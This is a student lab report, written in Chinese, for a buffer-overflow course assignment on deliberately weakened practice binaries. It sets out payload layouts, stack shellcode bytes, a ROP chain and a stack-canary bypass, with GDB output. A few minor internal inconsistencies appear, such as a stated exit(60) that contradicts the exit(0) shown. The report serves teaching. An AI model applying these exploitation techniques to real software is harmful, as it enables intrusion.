# Lab 3 AttackLab 实验报告

姓名：　　　　　学号：　　　　　日期：2026-11-27

## 0 实验环境

| 项目 | 值 |
|---|---|
| 操作系统 | Ubuntu 24.04 LTS，x86-64，glibc 2.39 |
| 调试器 | GNU gdb 15.1，配合 GEF 插件 |
| Python | 3.12.3 |
| 靶子程序 | `attack/dark-calc`、`attack/dark-calc-nx`、`attack/dark-log`（未经修改，sha256 与仓库原始文件一致） |

![图 0-1 靶子文件的 sha256 校验](figs/fig-0-1-env-hash.png)

![图 0-2 调试器与 Python 版本](figs/fig-0-2-env-version.png)

---

## 1 观察栈帧 `input`（20 分）

### 1.1 `input` 函数是谁调用的？

`input` 由 `main` 调用。

在 `input` 入口下断点后，GEF 的 `trace` 区块显示调用栈如下：

~~~
[#0] 0x40197b -> input()
[#1] 0x401ad1 -> main()
~~~

`#0` 是当前停住的位置（`input` 的 `0x40197b`），其上一层 `#1` 为 `0x401ad1 -> main()`，即 `main+0x0e`（十进制 14）。
用 `disas main` 可以看到 `main` 在 `0x401acc` 处执行 `call 0x401977 <input>`，而 `0x401ad1` 恰好是这条 `call` 的下一条指令。`call` 指令的语义是"把下一条指令的地址压栈，然后跳转"，所以栈上这个返回地址正好证明：**`input` 是被 `main` 从 `0x401acc` 处调用的**。用 `info symbol 0x401ad1` 也可以验证，它会打印 `main + 14 in section .text`。

![图 1-1 GEF trace 区块：input 由 main 调用](figs/fig-1-1-trace.png)

### 1.2 `input` 的前三条指令在做什么？`$rbp` 指向的内存中的值来自哪里？

断点处 `code:x86:64` 显示的前三条指令为：

~~~
0x401977 <input+0x00>  push rbp
0x401978 <input+0x01>  mov  rbp, rsp
0x40197b <input+0x04>  sub  rsp, 0x10
~~~

| 指令 | 作用 |
|---|---|
| `push rbp` | 把调用者（`main`）的帧基址 `rbp` 压入栈，`rsp` 减 8。这一步保存了上一层栈帧的位置，以便返回时恢复。 |
| `mov rbp, rsp` | 把 `rbp` 更新为当前栈顶。从此 `rbp` 就是 `input` 自己栈帧的底部，`[rbp]` 处保存的正是 `main` 的 `rbp`。 |
| `sub rsp, 0x10` | 把 `rsp` 再下移 16 字节，为局部数组 `char expression[16]` 预留空间，它落在 `[rbp-0x10, rbp-1]`。 |

![图 1-2 code:x86:64 中的前三条指令](figs/fig-1-2-code.png)

三条指令合称函数的 **prologue（序言）**：保存调用者的帧基址、建立自己的栈帧、为局部变量分配空间。

**`$rbp` 指向的值来自哪里**：断点处 `$rbp = 0x721000800fe0`，该地址中存放的值是 `0x721000800ff0`（GEF `stack` 区块第一行 `+0x0000`）。这个值来自 **`main` 的 `rbp`** —— 它是 `input` 执行 `push rbp` 时，把当时 `rbp` 寄存器中的值（也就是 `main` 的帧基址 `0x721000800ff0`）压栈写进去的；而 `main` 的 `rbp` 又由 `main` 自己的 prologue（`0x401ac3` 的 `push rbp` 与 `0x401ac4` 的 `mov rbp, rsp`）建立。

换句话说：**每个函数的 `[rbp]` 都指向它调用者的栈帧底部**，这些值串联起来就构成了调用栈的帧链。GEF 的 `trace` 正是靠这条链一路爬回去的。

> 补充：本程序的栈地址被 `dark-calc` 中的 `init_fixed_stack()` 用 `mmap` 固定在 `0x721000000000` 附近（且权限为可读可写可执行），因此这里 `$rbp` 是固定值，而不是通常的 `0x7fff...` 地址。

![图 1-3 断点处的 rsp / rbp / rip](figs/fig-1-2-registers.png)

### 1.3 调用栈上 `$rbp + 8` 处存的值是什么？

`$rbp + 8 = 0x721000800fe8`，该处存放的值是 **`0x0000000000401ad1`**，即 `main+0x0e`。

它是 `main` 调用 `input` 时的**返回地址**：`main` 在 `0x401acc` 执行 `call 0x401977 <input>` 时，`call` 指令会自动把下一条指令的地址 `0x401ad1` 压到栈顶。`input` 执行 `ret` 时正是从这个位置弹出地址，把控制权交还给 `main`。

![图 1-4 栈上 [rbp] 与 [rbp+8] 的内容](figs/fig-1-3-stack.png)

这个值的存在无法由 `input` 自己的汇编代码解释——`input` 只写了 `[rbp-0x10, rbp-1]`（`gets` 写入 `expression`）和 `[rbp]`（`push rbp`），`[rbp+8]` 是调用者留下的。

### 1.4 是哪一行汇编代码在 `$rbp + 8` 处存入了值？

是 **`main` 中 `0x401acc` 处的 `call 0x401977 <input>`**。

验证方法：在 `main` 的 `0x401ac7`（`mov eax, 0x0`）处下断点，用 `si` 逐条执行：

1. 执行 `0x401ac7 mov eax, 0x0` 后，`rsp = 0x721000800ff0`；
2. 执行 `0x401acc call 0x401977 <input>` 后，`rsp = 0x721000800fe8`，且 `[0x721000800fe8] = 0x401ad1`；
3. 进入 `input`，执行完 prologue 后 `rbp = 0x721000800fe0`，于是 `0x721000800fe8` 正是 `[rbp + 8]`。

因此，`[rbp+8]` 处的值不是 `input` 写入的，而是调用者 `main` 的 `call` 指令压入的。


### 1.5 `call`、prologue、`leave`、`ret` 各自的作用

从 `input` 被调用到返回，四个动作的完整过程：

| 动作 | 指令 | 对栈的影响 | 作用 |
|---|---|---|---|
| `call` | `call 0x401977 <input>` | `rsp -= 8`，`[rsp] = 返回地址` | 把返回地址压栈，然后跳转到被调函数入口。 |
| prologue | `push rbp` / `mov rbp,rsp` / `sub rsp,0x10` | `rsp -= 8`，再 `rsp -= 16` | 保存调用者的帧基址、建立自己的栈帧、为局部变量分配空间。 |
| `leave` | `mov rsp,rbp` / `pop rbp` | `rsp = rbp`，然后 `rsp += 8` | `mov rsp,rbp` 丢弃局部变量区；`pop rbp` 恢复调用者的帧基址。 |
| `ret` | `ret` | `rsp += 8` | 从栈顶弹出返回地址送进 `rip`，控制流回到调用者的下一条指令。 |

实测栈指针的变化（`dark-calc` 的固定栈）：

~~~
main 执行 call 之前        rsp = 0x721000800ff0
call 压入返回地址后        rsp = 0x721000800fe8   [rsp] = 0x401ad1
执行 push rbp 后           rsp = 0x721000800fe0   [rsp] = 0x721000800ff0
执行 sub rsp,0x10 后       rsp = 0x721000800fd0   <- expression 从这里开始
执行 leave: mov rsp,rbp    rsp = 0x721000800fe0
执行 leave: pop rbp        rsp = 0x721000800fe8
执行 ret                   rsp = 0x721000800ff0   <- 回到 main 调用前的位置
~~~

`call` + prologue 建立栈帧（进入函数），`leave` + `ret` 销毁栈帧（返回调用者），两者严格对称，函数返回后 `rsp` 与调用前完全一致。

**这一节的意义**：返回地址固定放在 `[rbp+8]`，而局部缓冲区在 `[rbp-0x10]`。只要往缓冲区里写超过 24 字节的数据，就能改写返回地址——这正是后续所有攻击的出发点。

---

## 2 用不同长度的字符串测试 `dark-calc`（5 分）

`input` 用 `gets(expression)` 读入，而 `expression` 只有 16 字节，`gets` 却不做任何长度检查；此外 `gets` 还会在末尾补一个 `\0`。因此实际写入长度 = 输入字符数 + 1。

测试方法：把 20 / 32 个 `A` 作为输入喂给程序。

~~~bash
python3 -c "print('A'*20)" | ./dark-calc
python3 -c "print('A'*32)" | ./dark-calc
~~~

### 2.1 输入 20 个字符：程序不报错

~~~
Enter an expression (length up to 15):
Executing: echo $((AAAAAAAAAAAAAAA))
0
~~~

程序正常打印结果，然后回到循环开头再次提示输入，**没有任何报错**。（若输入到此就结束（EOF），第二次 `gets` 会返回 `NULL`，程序会打印 `42_is_The_Ànswer` 并以退出码 0 退出。）

原因：20 个 `A` 加末尾 `\0` 共 21 字节，写入范围是 `[rbp-0x10, rbp+0x4]`。它覆盖了 `expression` 的全部 16 字节，并淹没了保存的 `rbp`（`[rbp]`）的**低 5 个字节**，但**没有碰到 `[rbp+8]` 处的返回地址**。`leave` 只是把被写坏的 `rbp` 弹出到寄存器里，而 `main` 在 `input` 返回后并不使用 `rbp` 去访问内存（它只做 `mov eax,0` 和 `call eval`），所以这个"坏值"一直没有被用到，程序看起来一切正常。


![图 2-1 输入 20 个字符：程序不报错](figs/fig-2-1.png)

### 2.2 输入 32 个字符：程序崩溃

~~~
$ ./dark-calc
Enter an expression (length up to 15):
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA          <- 手敲的 32 个 A（终端回显）
段错误 (核心已转储)
~~~

（那行 `A` 是终端把你敲进去的字符原样回显出来的；`gets` 不限制长度，你敲多少它收多少。）

程序在 `input` 返回时崩溃，退出码 139（即 128 + 11，11 是 `SIGSEGV`）。

原因：32 个 `A` 加 `\0` 共 33 字节，写入范围是 `[rbp-0x10, rbp+0x11]`，其中第 25～32 个字节（相对缓冲区偏移 24～31）正好落在 `[rbp+8]`，把返回地址改写成了 `0x4141414141414141`（8 个 `A` 的 ASCII 码）。`input` 执行 `ret` 时把这个值弹进 `rip`，CPU 试图从 `0x4141414141414141` 取指令，该地址不在进程的地址空间内，于是触发段错误。


![图 2-2 输入 32 个字符：段错误](figs/fig-2-2.png)

### 2.3 用 GDB 观察超量数据写到了哪里

在 GDB 中于 `input` 的 `leave` 指令（`0x4019d5`）处下断点，用 32 个 `A` 作为输入，此时 `gets` 已执行完，查看 `[rbp-0x10]` 起的内存：

~~~
(gdb) x/6gx $rbp-0x10
0x721000800fd0: 0x4141414141414141  0x4141414141414141
0x721000800fe0: 0x4141414141414141  0x4141414141414141
0x721000800ff0: 0x0000721000801000  0x0000000000000000
~~~

可以看到从缓冲区起点 `0x721000800fd0` 开始，连续 4 个 8 字节全被 `0x41` 填满——超出的数据并没有被丢弃，而是**沿着高地址方向一路覆盖下去**，依次淹没了保存的 `rbp`（`0x...fe0`）和返回地址（`0x...fe8`）。

这正是"缓冲区溢出"的本质：写缓冲区时没有边界检查，越界部分直接改写了栈上相邻的数据。

### 2.4 小结

从 `expression` 缓冲区起点到返回地址的距离为：

~~~
16 字节（expression 本身）+ 8 字节（保存的 rbp）= 24 字节 = 0x18
~~~

只要输入是 **24 字节填充 + 8 字节目标地址**，就能在不破坏其他数据的前提下精确改写 `input` 的返回地址。这个 `0x18` 是后续三个 exploit 任务的共同基础。

---

## 3 任务一：利用缓冲区溢出执行 `./malware`（30 分）

### 3.1 目标

`dark-calc` 同目录下有一个 `malware` 脚本，直接运行它只会打印 `did NOT successfully detonate the bomb`——因为它会沿着进程树往上找，只有发现自己的祖先是 `dark-calc` 才算“成功引爆”。

所以这个任务要求：**通过 `input()` 的缓冲区溢出劫持控制流，让 `dark-calc` 自己去执行 `./malware`。**

### 3.2 程序结构分析

`input()` 的关键代码（0x401977 起）：

~~~
0x40197b  sub  rsp, 0x10          ; char expression[16]
0x401993  lea  rax, [rbp-0x10]
0x401997  mov  rdi, rax
0x40199a  call gets@plt           ; gets(expression)  <- 漏洞点，无长度检查
0x4019c3  lea  rax, [rbp-0x10]
0x4019ca  mov  edi, 0x6030d0      ; command_buf
0x4019cf  call strcpy@plt         ; strcpy(command_buf, expression)
0x4019d5  leave
0x4019d6  ret
~~~

`eval()` 里真正执行命令的位置（0x401a6b）：

~~~
0x401a6b  mov  edi, 0x6030d0      ; edi = command_buf
0x401a70  call system@plt         ; system(command_buf)
0x401a75  ... fflush(stdout)
0x401a85  leave
0x401a86  ret
~~~

正常情况下，`eval()` 会先把 `command_buf` 改写成 `echo $(( 用户输入 ))` 再交给 `system`。
**但 `strcpy` 发生在 `input()` 里、`eval()` 之前**——也就是说 `command_buf` 此刻装的还是我们原始的输入。只要跳过 `eval()` 的拼接、直接跳到 `0x401a6b`，`system()` 就会执行我们写进 `command_buf` 的任意命令。

### 3.3 攻击设计

结合第 2 章的结论（缓冲区到返回地址的距离是 `0x18`），payload 分为四段：

| 偏移 | 长度 | 内容 | 作用 |
|---|---|---|---|
| 0x00 | 10 | `./malware\0` | 被 `strcpy` 复制进 `command_buf` |
| 0x0a | 6 | `AAAAAA` | 补齐到返回地址 |
| 0x10 | 8 | `0x721000800fe8` | 覆盖 saved rbp，指向返回地址槽本身 |
| 0x18 | 8 | `0x401a6b` | 覆盖返回地址 → `mov edi, command_buf; call system` |
| 0x20 | 8 | `0x401880` | `exit@plt`，让 `eval()` 返回时干净退出 |

![图 3-1 payload.py 生成的 40 个字节](figs/fig-3-1.png)

第二段的 `0x401a6b` 是关键：它不是函数的开头，而是 `eval()` 中间一条普通指令，跳过它并不会破坏任何前提——`command_buf` 已经被 `strcpy` 填好了。

第四段用了一点技巧：被跳过的 `eval()` 结尾还有一次 `leave; ret`，此时 `rbp` 仍指向 `input` 的栈帧。我们把 saved rbp 改成“返回地址槽”的地址，`leave` 就会把 `rsp` 挪到那里，紧接着的 `ret` 正好弹出我们放在偏移 0x20 的 `exit@plt`，程序于是**干净退出而不是崩溃**。

> 为什么不用“自己拼一条完整 ROP 链”的写法？因为这块栈的顶部 `0x721000801000` 被 `init_fixed_stack()` 用 `mprotect` 设成了 guard page（`PROT_NONE`），缓冲区往上**只有 48 字节**可写，容不下长链。这也是实验手册提示“可写空间有限”的原因。

### 3.4 实验结果

~~~
$ cd attack && python3 ../payload.py | ./dark-calc


systemd,1 --system --deserialize=108 splash
  `-sshd,1714
      `-sshd,38821
          `-sshd,38865
              `-bash,38866 -c bash demo.sh
                  `-bash,38867 demo.sh
                      `-dark-calc,38884
                          `-sh,38885 -c -- ./malware
                              `-malware,38886 ./malware

### The bomb was triggered by the dark-calc process. ###
### You have successfully detonated the bomb! Congratulations! ###

exit=16
~~~

![图 3-2 攻击结果：进程树与炸弹输出](figs/fig-3-2.png)

`pstree` 的输出就是最直接的证据：`dark-calc` 通过 `sh -c ./malware` 拉起 `malware`，进程树上 `dark-calc` 确实是它的祖先，所以脚本判定“引爆成功”。

（退出码 16 是 `exit@plt` 被调用时 `rdi` 里的残留值，不影响结果；关键是进程正常结束、没有段错误。）

### 3.5 小结

这个任务的要点有三条：

1. 溢出的**长度必须精确**：24 字节填充正好覆盖 `expression` 和 saved rbp，不碰其他数据；
2. 劫持的**目标要选对**：与其自己构造 `system("./malware")` 的调用（需要 `pop rdi` 等 gadget 且空间不够），不如直接跳进 `eval()` 里“参数已经准备好”的那条指令；
3. 攻击者只需要一次 `gets`，就同时控制了**数据**（`command_buf`）和**控制流**（返回地址）。

---

## 4 用 GDB 检查 `main` 函数的机器码（5 分）

### 4.1 实验步骤

在 `input` 入口断下后，用 `x` 命令检查 `main` 起始地址附近的内存：

~~~
(gdb) x/14xb 0x401ac3
0x401ac3 <main>:  0x55 0x48 0x89 0xe5 0xb8 0x00 0x00 0x00
0x401acb <main+8>: 0x00 0xe8 0xa6 0xfe 0xff 0xff

(gdb) x/5i 0x401ac3
0x401ac3 <main>:      push rbp
0x401ac4 <main+1>:    mov  rbp, rsp
0x401ac7 <main+4>:    mov  eax, 0x0
0x401acc <main+9>:    call 0x401977 <input>
0x401ad1 <main+14>:   mov  eax, 0x0
~~~

### 4.2 前三行汇编对应的机器码

| 汇编 | 机器码 | 长度 | 内存区间 |
|---|---|---|---|
| `push rbp` | `55` | 1 字节 | `0x401ac3` |
| `mov rbp, rsp` | `48 89 e5` | 3 字节 | `0x401ac4` – `0x401ac6` |
| `mov eax, 0x0` | `b8 00 00 00 00` | 5 字节 | `0x401ac7` – `0x401acb` |

紧跟其后的 `0x401acc` 是 `e8 a6 fe ff ff`，即 `call 0x401977 <input>`。

### 4.3 机器码在内存中的排列

机器码在内存中**按字节顺序、从低地址向高地址连续存放**，每条指令的首字节就是它的起始地址。

~~~
地址        字节                                 对应指令
0x401ac3    55                                   push rbp
0x401ac4    48 89 e5                             mov rbp, rsp
0x401ac7    b8 00 00 00 00                       mov eax, 0x0
0x401acc    e8 a6 fe ff ff                       call 0x401977
~~~

有两处值得注意：

1. **多字节的操作数和地址是“小端序”存放的**：`call` 后面那 4 字节 `a6 fe ff ff` 是相对偏移 `0xfffffea6`（一个负数），`0x401ad1 + 0xfffffea6 = 0x401977`，正好是 `input` 的地址。
2. **指令变长、边界不对齐**：同样一条赋 0 的操作，`mov rbp,rsp` 只占 3 字节，而 `mov eax,0` 因为带了 4 字节立即数占 5 字节。所以“下一条指令在哪里”并不能靠固定步长算出来，必须逐条解码——这也是为什么 CPU 取指要严格按指令边界走。

用 `si` 逐条执行并观察 `rip`，可以看到它依次变成 `0x401ac3 → 0x401ac4 → 0x401ac7 → 0x401acc`，与上表的起始地址一一对应。

### 4.4 与后续攻击的关系

既然机器码就是一段可以被 CPU 执行的字节序列，那么只要能让 `rip` 指向我们控制的内存，这段内存里的字节就会被当成程序执行——这就是任务二“栈空间执行”的基础。而 x86-64 的指令变长、字节流中处处可以“重新对齐”出别的指令，正是任务三 ROP 能从一个 `ret` 指令的中间字节里找出 `pop rdi` gadget 的原因。
---

## 5 任务二：栈空间执行（30 分）

### 5.1 前提：这个程序的栈是“假的”

正常情况下现代系统的栈是**可读可写但不可执行**的（NX），地址还会被 ASLR 随机化。但 `dark-calc` 里有一个源码没给出的 `init_fixed_stack()`（`0x401add`），它做了三件事：

~~~
0x401afd  mov  ecx, 0x100022      ; MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE
0x401b02  mov  edx, 7             ; PROT_READ|PROT_WRITE|PROT_EXEC
0x401b07  mov  rsi, 0x802000      ; 长度 0x802000
0x401b0a  movabs rdi, 0x721000000000
0x401b14  call mmap@plt           ; 在固定地址造一块可读可写可执行的“栈”
~~~

随后它把 `mmap` 区域的最低一页和最高一页（`base` 与 `base+0x801000`）用 `mprotect(..., PROT_NONE)` 设成 guard page，并把栈顶指针（全局变量）记成 `base + 0x801000`。最后 `__wrap_main`（`0x401c0e`）在调用 `main` 之前把 `rsp` 掰到这块内存上。

于是：**栈地址固定为 `0x721000800fd0`（缓冲区），而且可执行。** 任务一、任务二能成功，靠的正是这两点；任务三、任务四换成了正常的二进制，这两条“作弊”就不存在了。

### 5.2 shellcode 设计

目标是让程序打印 `Hope A will be your grade!`，也就是调用 `grade_eval(4)`（`0x401a87`）。shellcode 只有 24 字节可用（再往上就是返回地址槽），因此尽量精简：

~~~
地址              机器码                汇编
0x721000800fd0    6a 04                 push 4
0x721000800fd2    5f                    pop  rdi            ; edi = 4
0x721000800fd3    b8 87 1a 40 00        mov  eax, 0x401a87
0x721000800fd8    ff d0                 call rax            ; 返回地址 = 0x...fda
0x721000800fda    eb 14                 jmp  0x721000800ff0
                  ......（填充）
0x721000800fe8    地址槽                0x721000800fd0      ; 覆盖返回地址
0x721000800ff0    b8 3c 00 00 00        mov  eax, 60
0x721000800ff5    31 ff                 xor  edi, edi
0x721000800ff7    0f 05                 syscall             ; exit(0)
~~~

![图 5-1 payload_dark.py 生成的 41 字节](figs/fig-5-1.png)

这里有一个坑值得记录：`grade_eval` 的 prologue 里有 `sub rsp, 0x10` 和 `mov dword ptr [rbp-4], edi`，后者会写 4 个字节到 `0x721000800fdc`。如果 `call` 之后紧接着就写退出代码，这段代码会被 `grade_eval` 自己抹掉。所以 shellcode 用一条 `jmp +0x14` 跳过这 16 字节，把退出代码放到返回地址槽上方（`0x...ff0`），那里 `grade_eval` 不会碰。

### 5.3 实验结果

~~~
$ cd attack && python3 ../payload_dark.py | ./dark-calc
Enter an expression (length up to 15):

 Hope A will be your grade!
exit=0
~~~

![图 5-2 栈上 shellcode 执行结果](figs/fig-5-2.png)

进程以退出码 0 正常结束——`syscall` 直接调用了 `exit(60)`，没有崩溃。

### 5.4 小结

栈空间执行的关键是“**把数据变成代码**”：我们写进缓冲区的字节本身没有任何意义，但当 `ret` 把 `rip` 指向缓冲区首地址时，CPU 就开始按指令逐条执行它们。

这个任务之所以还能成立，是因为助教刻意提供了固定且可执行的栈。真实系统上 NX 会让这段 shellcode 根本跑不起来，这正是任务三要面对的问题。

---

## 6 任务三：ROP（20 分）

### 6.1 面对的三个保护

`dark-calc-nx` 与 `dark-calc` 的区别：

| 保护 | 说明 | 对攻击的影响 |
|---|---|---|
| NX（栈不可执行） | 栈页没有执行权限 | 不能再往栈上写 shellcode |
| ASLR（栈随机化） | 每次运行的栈地址都不同 | 不能硬编码栈地址 |
| 非 PIE | 代码段固定加载在 `0x400000` | **代码段里的地址仍然可以硬编码** |

最后一行就是突破口：既然栈上的地址不可知、栈又不能执行，那就**全部改用代码段里现成的指令片段（gadget）**，用 `ret` 把它们串起来。

### 6.2 寻找 gadget

`objdump` / GDB 查看 `__libc_csu_init` 的尾部：

~~~
(gdb) x/6i 0x401a29
0x401a2a:  pop rbx
0x401a2b:  pop rbp
0x401a2c:  pop r12
0x401a2e:  pop r13
0x401a30:  pop r14
0x401a32:  pop r15
0x401a34:  ret

(gdb) x/9xb 0x401a2c
0x401a2c:  41 5c 41 5d 41 5e 41 5f c3
~~~

注意 `0x401a32` 处的 `41 5f`（`pop r15`）后面跟着 `c3`（`ret`）。如果**不按指令边界、而是从 `0x401a33` 开始解码**，得到的字节是 `5f c3`，也就是：

~~~
0x401a33: 5f   pop rdi
0x401a34: c3   ret
~~~

这就是有名的 **“gadget 藏在指令中间”**：x86-64 是变长指令集，任何字节都可能成为一条新指令的开头。

### 6.3 构造 ROP 链

| 栈上偏移 | 值 | 作用 |
|---|---|---|
| 0x00 – 0x17 | `A` × 24 | 填充 `expression` + saved rbp |
| 0x18 | `0x401a34` | `ret`（仅用于栈对齐） |
| 0x20 | `0x401a33` | `pop rdi; ret` |
| 0x28 | `4` | → `rdi = 4` |
| 0x30 | `0x401978` | `grade_eval` |
| 0x38 | `0x4016e0` | `exit@plt` |

![图 6-1 ROP 链的 64 字节](figs/fig-6-1.png)

**关于第一个 `ret`**：函数入口处 `rsp` 应当是 `16 字节对齐 + 8`（因为 `call` 会压入 8 字节返回地址）。我们通过 `ret` 直接跳进 `grade_eval` 时，`rsp` 是 16 字节对齐的，`grade_eval` 内部的 `printf` 会用到 `movaps` 对齐访问，栈不对齐就会崩在 libc 里。因此在链首多放一个 `ret` gadget，相当于“空跳一次”，把 `rsp` 额外抬高 8 字节，问题就解决了。

被 `grade_eval` 调用时 `rsp` 的对齐情况：

~~~
                                    rsp mod 16
input 的 ret 弹出 0x401a34 时             0
ret gadget 弹出 0x401a33 时               8
pop rdi 弹出 4 时                         0
弹出 0x401978，进入 grade_eval            8   <= 正确对齐
~~~

### 6.4 实验结果

~~~
$ cd attack && python3 ../payload_rop.py | ./dark-calc-nx
Enter an expression (length up to 15):

 Hope A will be your grade!
exit=16
~~~

![图 6-2 ROP 攻击结果](figs/fig-6-2.png)

整个过程中**栈上没有任何一个字节被执行**，所有指令都来自 `dark-calc-nx` 自己的 `.text` 段，栈只是被当作“返回地址的传送带”。栈地址每次运行都不同也没关系——我们只依赖 `0x401xxx` 这些固定地址。

---

## 7 任务四：绕过 Canary（20 分）

### 7.1 结构体与栈帧布局

`dark-log` 的 `input()` 在编译时开启了 Stack Protector。`struct log_frame` 的成员顺序是固定的，于是栈帧布局为：

~~~
高地址
  [rbp+0x08]  return address
  [rbp+0x00]  saved rbp
  [rbp-0x08]  canary          <-- 编译器插入，返回前会校验
  [rbp-0x18]  pad[8]
  [rbp-0x20]  len             (int)
  [rbp-0xa0]  logMsg[128]
  [rbp-0x120] expression[128] <-- gets() 写入
低地址
~~~

`input()` 里那句 `memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression))` 被内联编译成了 `0x401719` – `0x4017d7` 的一长串 `mov`，其目的地址的计算方式是：

~~~
0x401719  mov  eax, [rbp-0x20]    ; eax = f.len
0x40171e  lea  rdx, [rbp-0x120]   ; rdx = &f.expression
0x401725  sub  rdx, -0x80         ; rdx = expression + 0x80 = &f.logMsg
0x401729  add  rax, rdx           ; rax = &f.logMsg + f.len   <= 目的地址
~~~

### 7.2 为什么不能“硬来”

`gets` 从 `expression` 开始往高地址写，要改到返回地址就必须**经过 canary**；而 canary 的值每次运行都由内核随机生成（`fs:0x28`），我们不知道。硬写只会把 canary 改坏，函数返回前的 `xor rax, [fs:0x28]; jne __stack_chk_fail` 会把进程直接杀掉。

### 7.3 突破口：让 `memcpy` 替我们“跳过”canary

关键在于：**`len` 字段位于 canary 的下方**。

~~~
偏移 0x100 – 0x103   len        <- gets 能写到，canary 在 0x118
偏移 0x118           canary     <- 我们一字节都不碰
~~~

所以只要让输入正好 0x104 字节（`gets` 还会补一个 `\0` 落在 `pad` 里），就可以**只改 `len`、不动 canary**。接着把 `len` 设成 `0xa8`：

~~~
目的地址 = &logMsg + len = (rbp - 0xa0) + 0xa8 = rbp + 8   <= 正好是返回地址
~~~

于是 `memcpy` 会把 `expression` 的前 128 字节（我们完全控制）写到 `rbp+8` 开始的返回地址区，而**源数据根本不是从 canary 旁边经过的**——它是一次“指针偏移”式的写入，天然跳过了 canary。

| 偏移 | 长度 | 内容 |
|---|---|---|
| 0x00 | 8 | `0x4018a4`（`ret`，栈对齐） |
| 0x08 | 8 | `0x4018a3`（`pop rdi; ret`） |
| 0x10 | 8 | `4` |
| 0x18 | 8 | `0x401677`（`grade_eval`） |
| 0x20 | 8 | `0`（`grade_eval` 返回后无处可去，进程崩溃） |
| 0x20 – 0xff | – | `B` 填充 |
| 0x100 | 4 | `0xa8`（覆盖 `len`） |

![图 7-1 payload_canary.py 的 260 字节](figs/fig-7-1.png)

### 7.4 实验结果

~~~
$ cd attack && python3 ../payload_canary.py | ./dark-log
Enter a log message:

 Hope A will be your grade!
~~~

![图 7-2 绕过 Canary 的攻击结果](figs/fig-7-2.png)

消息打印之后进程段错误退出——这是预期的：`grade_eval` 返回后链上已经没有下一个地址了，而且输出早已被 `grade_eval` 里的 `fflush(stdout)` 刷出。

### 7.5 思考：怎样重排局部变量才能防住这种攻击？

这次能绕过，本质原因是**结构体把 `len` 放在了 canary 的下方**，攻击者可以在不触碰 canary 的前提下改掉它，再借 `memcpy` 的指针运算“跳着写”。可以从三个层面修复：

1. **把控制数据挪到 canary 之上**：让 `len`（以及任何会被当作长度、下标、指针用的字段）位于 canary 与返回地址之间，攻击者想改它就必须先过 canary；
2. **把字符数组放到结构体末尾**，紧邻 canary：这样溢出缓冲区会第一时间撞上 canary，没有任何“可跳的中间层”；
3. **根本上不给“可变长度 + 指针运算”的组合**：这次攻击的第二个必要条件是 `memcpy` 的目的地址由 `len` 计算，只要改成 `memcpy(f.logMsg, ...)` 并把长度写成常量，或者在拷贝前校验 `len` 的范围，这条路径就断了。

现代编译器（GCC 的 `-fstack-protector-strong` / Clang 的变量重排）做的正是前两条：把数组等“可被溢出”的对象尽量放在靠近 canary 的位置，把标量变量放到更远的地方。

---

## 8 总结

| 任务 | 保护机制 | 攻击手法 | 关键点 |
|---|---|---|---|
| 任务一 | 无 | 覆盖返回地址，跳进 `eval` 现成的 `system` 调用 | 精确的 24 字节偏移 + 控制 `command_buf` |
| 任务二 | 无（栈被刻意做成 RWX + 固定地址） | 栈上写 shellcode，返回到栈 | 数据即代码 |
| 任务三 | NX + ASLR（非 PIE） | ROP：`pop rdi; ret` + `grade_eval` | gadget 藏在指令中间；栈对齐 |
| 任务四 | NX + ASLR + Canary | 改 `len` 让 `memcpy` 跳过 canary | 溢出点与写入点不在同一处 |

几个印象最深的体会：

1. **漏洞的根源永远是“信任了外部输入”**：`gets` 不检查长度，`strcpy` 不检查目标大小，`memcpy` 不检查来源可信性——三者叠加，才有了这四个任务。
2. **保护机制是分层的，但层与层之间有缝隙**：NX 挡住了栈上执行，ROP 就用代码段的片段；Canary 挡住了顺序覆盖，就换一条写入路径绕过去。安全不是某一种机制，而是多种机制叠加后的“成本”。
3. **理解栈帧比背 payload 重要**：一旦真正看清 `call` 压返回地址、prologue 建帧、`leave`/`ret` 拆帧这条主线，后面所有的偏移、对齐、gadget 都只是这条主线的推论。
